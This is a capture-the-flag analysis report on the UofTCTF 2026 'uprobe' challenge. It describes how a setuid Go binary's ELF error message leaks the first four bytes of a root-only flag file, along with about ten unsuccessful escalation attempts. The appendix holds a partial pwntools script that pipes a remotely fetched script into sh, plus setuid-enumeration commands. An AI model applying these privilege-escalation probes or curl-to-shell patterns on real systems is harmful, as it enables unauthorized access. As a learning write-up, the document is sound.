# UofTCTF 2026 - uprobe Challenge Analysis

**Challenge Name:** uprobe
**Category:** pwn
**Description:** "uprobes are cool"
**Remote:** `nc 136.107.76.27 5000`
**Date:** 2026-01-10
**Status:** Partial - First 4 bytes leaked, full flag extraction blocked

---

## Table of Contents
1. [Executive Summary](#executive-summary)
2. [Known Facts and Verified Behaviors](#known-facts-and-verified-behaviors)
3. [Observed Artifacts and Evidence](#observed-artifacts-and-evidence)
4. [Techniques Attempted](#techniques-attempted)
5. [Invalid Hypotheses and Misdirections](#invalid-hypotheses-and-misdirections)
6. [Remaining Uncertainties](#remaining-uncertainties)
7. [Prioritized Next Steps](#prioritized-next-steps)
8. [Appendix: Code Snippets and Commands](#appendix-code-snippets-and-commands)

---

## Executive Summary

This challenge involves a setuid root binary (`uprobe-runner`) that can read a protected flag file. An information leak vulnerability exists in the ELF parsing error message, which reveals the first 4 bytes of any file passed to it.

**Current Progress:**
- Successfully leaked bytes 0-3: `[117 111 102 116]` = `"uoft"`
- Confirmed flag format: `uoftctf{...}`
- Flag is 34 bytes total (content is 24 characters + wrapper)
- **Blocked:** Cannot find method to leak bytes 4-33

---

## Known Facts and Verified Behaviors

### Environment
| Property | Value |
|----------|-------|
| Kernel | Linux 6.12.47 x86_64 |
| System | Buildroot in QEMU |
| User | `ctf` (unprivileged) |
| CPU Features | SMEP, SMAP enabled |
| KASLR | Enabled |

### Flag File
| Property | Value |
|----------|-------|
| Path | `/flag` |
| Permissions | `----------` (000) |
| Owner | root:root |
| Size | 34 bytes |
| Content (local fake) | `uoftctf{FAKEFLAG}` |

### Setuid Binaries
| Binary | Path | Notes |
|--------|------|-------|
| uprobe-runner | `/usr/bin/uprobe-runner` | `-rwsr-sr-x`, primary attack vector |
| busybox | `/bin/busybox` | `-rwsr-xr-x`, drops privileges for most applets |

### uprobe-runner Behavior
```
Usage: uprobe-runner <binary_path> <offset>
```

1. Parses `binary_path` as ELF using cilium/ebpf library
2. If ELF magic check fails: prints error with first 4 bytes
3. If ELF valid: attaches uprobe at specified offset
4. Waits for uprobe triggers, outputs "UPROBE triggered!" via perf

### Verified Information Leak
```bash
$ uprobe-runner /flag 1
2026/01/10 21:48:27 opening executable: parse ELF file: bad magic number '[117 111 102 116]' in record at byte 0x0
```

**Decoded:** `[117, 111, 102, 116]` → ASCII `"uoft"`

---

## Observed Artifacts and Evidence

### Source Code Analysis

**uprobe-runner.go** (key section):
```go
ex, err := link.OpenExecutable(binary)
if err != nil {
    log.Fatalf("opening executable: %s", err)
}

up, err := ex.Uprobe("", objs.HandleUprobe,
    &link.UprobeOptions{
        Address: offset,
    },
)
```

**uprobe.bpf.c** (BPF program):
```c
struct data_t {
    char msg[64];
};

SEC("uprobe")
int handle_uprobe(struct pt_regs *ctx) {
    struct data_t data = {};  // zero-initialized
    __builtin_memcpy(data.msg, "UPROBE triggered!\n", 18);
    bpf_perf_event_output(ctx, &events, BPF_F_CURRENT_CPU, &data, sizeof(data));
    return 0;
}
```

### Go debug/elf Error Generation
From Go source (`debug/elf/file.go`):
```go
if ident[0] != '\x7f' || ident[1] != 'E' || ident[2] != 'L' || ident[3] != 'F' {
    return nil, &FormatError{0, "bad magic number", ident[0:4]}
}
```

**Critical Finding:** The offset is **hardcoded to 0**. The error format "in record at byte %#x" will always show `0x0` for magic check failures.

### Binary Analysis (Binary Ninja)
- Binary: statically linked Go executable (5.2MB)
- Embedded BPF bytecode at `0x73a8b8`
- Strings confirmed: "UPROBE triggered!\n", "GPL", error format strings
- No additional byte-leaking error paths found

---

## Techniques Attempted

### 1. Offset Parameter Manipulation
**Hypothesis:** The offset parameter might control which bytes are read from the file.

**Tests:**
```bash
uprobe-runner /flag 1      # Leaked: [117 111 102 116]
uprobe-runner /flag 4      # Leaked: [117 111 102 116]
uprobe-runner /flag 0x100  # Leaked: [117 111 102 116]
uprobe-runner /flag 999    # Leaked: [117 111 102 116]
```

**Result:** FAILED - Offset is for uprobe attachment point, not file reading. Always leaks bytes 0-3.

---

### 2. Alternative File Paths
**Hypothesis:** Different paths to /flag might trigger different parsing behavior.

**Tests:**
| Path | Result |
|------|--------|
| `/flag` | `[117 111 102 116]` |
| `/tmp/flaglink` (symlink to /flag) | `[117 111 102 116]` |
| `/proc/1/root/flag` | `[117 111 102 116]` |

**Result:** FAILED - All paths resolve to same file, same bytes leaked.

---

### 3. Fake ELF Files with Valid Magic
**Hypothesis:** Passing magic check might trigger subsequent errors that leak more bytes.

**Tests:**
```bash
printf "\x7fELF\x02\x01\x01\x00" > /tmp/fake
uprobe-runner /tmp/fake 1
# Result: "EOF" error, no bytes leaked

printf "\x7fELF\x02\x01\x01\x00...(64 bytes)" > /tmp/fake64
uprobe-runner /tmp/fake64 1
# Result: "EOF" error, no bytes leaked
```

**Result:** FAILED - Valid magic leads to EOF errors without byte dumps. Other ELF validation errors don't include raw byte values.

---

### 4. FIFO Race Condition
**Hypothesis:** Block uprobe-runner on a FIFO, then access /proc/[pid]/fd or /proc/[pid]/mem.

**Tests:**
```bash
mkfifo /tmp/fifo
uprobe-runner /tmp/fifo 1 &
# Attempt to read /proc/$!/fd/* or /proc/$!/mem
```

**Result:** FAILED
- Process blocks but /proc/[pid]/mem not readable for setuid process
- Cannot access file descriptors of root-owned process
- Timing too tight even with FIFO blocking

---

### 5. ar Archive Format
**Hypothesis:** ar archives contain ELF at different offsets; errors might show different byte offsets.

**Tests:**
```bash
# Manually constructed ar archive
printf "!<arch>\n..." > /tmp/test.a
uprobe-runner /tmp/test.a 1
# Result: "EOF" error
```

**Result:** FAILED - cilium/ebpf's OpenExecutable doesn't parse ar archives. Just treats file as raw ELF.

---

### 6. Special Device Files
**Hypothesis:** Device files might return different data.

**Tests:**
| Device | Result |
|--------|--------|
| `/dev/zero` | `[0 0 0 0]` |
| `/dev/urandom` | `[random bytes]` |
| `/dev/random` | "resource temporarily unavailable" |
| `/dev/mem` | `[83 255 0 240]` (BIOS data at phys addr 0) |

**Result:** Interesting but not exploitable - we can't point these to /flag content.

---

### 7. Busybox Setuid Operations
**Hypothesis:** Busybox setuid might allow reading /flag.

**Tests:**
```bash
busybox cat /flag    # Permission denied
busybox dd if=/flag  # Permission denied
busybox cp /flag     # Permission denied
```

**Result:** FAILED - Busybox drops root privileges for file operations.

---

### 8. BPF Output Analysis
**Hypothesis:** BPF perf output might contain uninitialized data leaking flag bytes.

**Analysis:**
```c
struct data_t data = {};  // Zero-initialized with {}
__builtin_memcpy(data.msg, "UPROBE triggered!\n", 18);
// Bytes 18-63 are zeros, not uninitialized
```

**Result:** FAILED - Struct is properly zero-initialized. No stack data leak.

---

### 9. Go Runtime Debug Variables
**Hypothesis:** GODEBUG might reveal additional information.

**Tests:**
```bash
GODEBUG=allocfreetrace=1 uprobe-runner /flag 1
GOTRACEBACK=crash uprobe-runner /flag 1
```

**Result:** FAILED - Same output, no additional data.

---

### 10. Core Dumps
**Hypothesis:** Force crash and analyze core dump for flag data.

**Tests:**
```bash
ulimit -c unlimited
uprobe-runner /flag 1
ls core*  # No core files generated
```

**Result:** FAILED - No crash occurs, process exits normally after error.

---

## Invalid Hypotheses and Misdirections

### 1. "Offset controls file read position"
**Wrong:** The offset parameter is for uprobe attachment (instruction address), not file I/O.

### 2. "ar archives trigger multi-offset parsing"
**Wrong:** cilium/ebpf doesn't support ar archive parsing. The "in record at byte %#x" format exists for potential future use but isn't triggered by ar files.

### 3. "BPF output contains register data"
**Wrong:** The BPF program explicitly constructs a 64-byte buffer with only the static message. `pt_regs` is passed to `bpf_perf_event_output` but not included in the output data.

### 4. "Race condition can catch /proc/pid/mem"
**Wrong:** Even with FIFO blocking, /proc/[pid]/mem for a setuid-root process requires root or same-user access. The `ctf` user cannot read it.

### 5. "Busybox retains setuid for all applets"
**Wrong:** Busybox is designed to drop privileges for most operations. The setuid bit only affects the initial process, not the applet execution.

---

## Remaining Uncertainties

### High Priority
1. **Is there another error path that leaks bytes at different offsets?**
   - Haven't found one, but Go/cilium/ebpf is large codebase

2. **Can uprobes themselves be used to leak data?**
   - Attaching uprobe to uprobe-runner at the moment it reads /flag?
   - The BPF program doesn't read registers/memory, but is there another way?

3. **Kernel-level exploitation?**
   - eBPF verifier bypass?
   - uprobe-related kernel vulnerabilities?

### Medium Priority
4. **Is the flag guessable from context?**
   - "uprobes are cool" → `uoftctf{upr0b3s_4r3_c00l...}`?
   - 24 character content is too long to brute force

5. **Is there a timing side-channel?**
   - File read timing based on content?
   - Unlikely given simple ELF parsing

### Low Priority
6. **Environment-specific exploitation?**
   - QEMU-specific vulnerabilities?
   - Buildroot configuration issues?

---

## Prioritized Next Steps

### Immediate (High Confidence)
1. **[ ] Research cilium/ebpf for additional error paths**
   - Clone repo, grep for FormatError or byte-printing patterns
   - Check if any BTF parsing errors leak data

2. **[ ] Analyze uprobe attachment to uprobe-runner itself**
   - Find offset where flag data is in registers
   - Determine if BPF output includes any register context

### Short-term (Medium Confidence)
3. **[ ] Test kernel uprobe interface directly**
   - `/sys/kernel/debug/tracing/uprobe_events`
   - Manual uprobe registration without cilium/ebpf

4. **[ ] Investigate perf event output format**
   - Does `RawSample` include headers/metadata?
   - Check for CPU/PID/timestamp data that could be useful

### Exploratory (Low Confidence)
5. **[ ] Flag guessing based on theme**
   - Generate wordlist from "uprobes are cool" variations
   - Test if challenge accepts partial flags

6. **[ ] Check for CTF writeups or hints**
   - This is UofTCTF 2026, may have hints published

---

## Appendix: Code Snippets and Commands

### Working Exploit Script (Partial)
```python
#!/usr/bin/env python3
from pwn import *
import subprocess
import re

def solve_pow(r):
    data = r.recvuntil(b'solution:')
    match = re.search(rb'sh -s (s\.[^\s]+)', data)
    challenge = match.group(1).decode()
    result = subprocess.run(
        f'curl -sSfL https://pwn.red/pow | sh -s {challenge}',
        shell=True, capture_output=True, text=True, timeout=120
    )
    r.sendline(result.stdout.strip().encode())
    return True

def main():
    r = remote('136.107.76.27', 5000)
    solve_pow(r)

    r.recvuntil(b'buildroot login:', timeout=60)
    r.sendline(b'ctf')
    r.recvuntil(b'$ ', timeout=10)

    # Leak first 4 bytes
    r.sendline(b'uprobe-runner /flag 1 2>&1')
    out = r.recvuntil(b'$ ', timeout=5)

    match = re.search(rb'\[(\d+)\s+(\d+)\s+(\d+)\s+(\d+)\]', out)
    if match:
        bytes_val = [int(match.group(i)) for i in range(1, 5)]
        chars = bytes(bytes_val).decode()
        print(f"Leaked: {bytes_val} = '{chars}'")

    r.interactive()

if __name__ == "__main__":
    main()
```

### Key Commands Reference
```bash
# Basic leak
uprobe-runner /flag 1 2>&1

# Check setuid binaries
find / -perm -4000 2>/dev/null

# Attach uprobe to busybox
uprobe-runner /bin/busybox 0xd640 2>&1 &
/bin/busybox echo test  # Trigger

# Create fake ELF
printf "\x7fELF\x02\x01\x01\x00" > /tmp/fake
uprobe-runner /tmp/fake 1 2>&1
```

---

## Revision History
| Date | Changes |
|------|---------|
| 2026-01-10 | Initial analysis, confirmed 4-byte leak, tested 10+ exploitation approaches |

---

*End of Analysis Report*
